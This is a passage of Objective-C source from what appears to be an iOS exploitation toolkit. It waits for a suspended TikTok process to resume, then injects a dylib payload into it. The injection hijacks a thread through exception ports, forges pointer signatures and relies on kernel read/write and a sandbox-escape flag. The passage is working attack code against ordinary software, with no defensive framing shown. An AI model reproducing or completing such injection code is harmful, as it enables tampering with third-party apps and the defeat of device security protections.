                                           &userStopCount, &pidsuspended,
                                           &frozen, logger)) {
                if (error) *error = RCError(227,
                    @"could not read target task suspension state");
                return NO;
            }
            BOOL suspended = suspendCount > 0 || userStopCount > 0 ||
                (pidsuspended & 1U) != 0;
            if (suspended) {
                errno = 0;
                int direct = RCDuoLocalSyscall(434, (long)resolvedPID);
                int directErrno = errno;
                RCLog(logger,
                      @"RC DUO RESUME direct pid=%d result=%d errno=%d",
                      resolvedPID, direct, directErrno);
                /* The app is background-suspended while Demo is foreground.
                 * The demo runs under a UIKit background task; the user opens
                 * TikTok right after tapping do it, and RunningBoard resumes
                 * it normally.  Poll cheaply for that foreground transition
                 * before deciding the target is still suspended. */
                for (unsigned waitTick = 0; suspended && waitTick < 60;
                     ++waitTick) {
                    usleep(100000);
                    if (!RCDuoReadTaskSuspendState(
                            resolvedTask, &suspendCount, &userStopCount,
                            &pidsuspended, &frozen, logger)) {
                        break;
                    }
                    suspended = suspendCount > 0 || userStopCount > 0 ||
                        (pidsuspended & 1U) != 0;
                    if (!suspended) {
                        RCLog(logger,
                              @"RC DUO RESUME foreground_pid=%d tick=%u suspend=%u user_stop=%u pidsuspended=%u",
                              resolvedPID, waitTick + 1, suspendCount,
                              userStopCount, pidsuspended);
                    }
                }
                if (suspended) {
                    RCLog(logger,
                          @"RC DUO RESUME incomplete pid=%d suspend=%u user_stop=%u pidsuspended=%u; aborting before target EXC_GUARD",
                          resolvedPID, suspendCount, userStopCount,
                          pidsuspended);
                    if (error) *error = RCError(230,
                        @"TikTok is still suspended; open TikTok right after tapping do it and retry");
                    return NO;
                }
                RCLog(logger,
                      @"RC DUO RESUME PASS pid=%d suspend=%u user_stop=%u pidsuspended=%u",
                      resolvedPID, suspendCount, userStopCount,
                      pidsuspended);
            } else {
                RCLog(logger,
                      @"RC DUO RESUME already-running pid=%d suspend=%u user_stop=%u pidsuspended=%u",
                      resolvedPID, suspendCount, userStopCount,
                      pidsuspended);
            }
        }
    }
    NSData *heldPayload = payload;
    RCDuoRemoteBody body = ^BOOL(
        RCDuoPACSigner *signer, uint64_t targetThread,
        uint64_t targetOriginalOptions, mach_port_t exceptionPort,
        RCDuoExceptionMessage *pending, BOOL *pendingActive,
        uint64_t targetProc, pid_t targetPID, krw_log_block_t bodyLogger,
        NSError **bodyError) {
        if (gRCDuoSandboxEscaped) {
            return RCDuoInjectDylibBodyLocal(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, targetProc, targetPID,
                heldPayload.bytes, heldPayload.length, bodyLogger, bodyError);
        }
        return RCDuoInjectDylibBody(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, targetProc, targetPID,
            heldPayload.bytes, heldPayload.length, bodyLogger, bodyError);
    };
    return RCRunDuoRemoteCall(NO, name, resolvedPID > 1 ? resolvedPID : -1,
                              body, nil, NULL, logger, error);
}
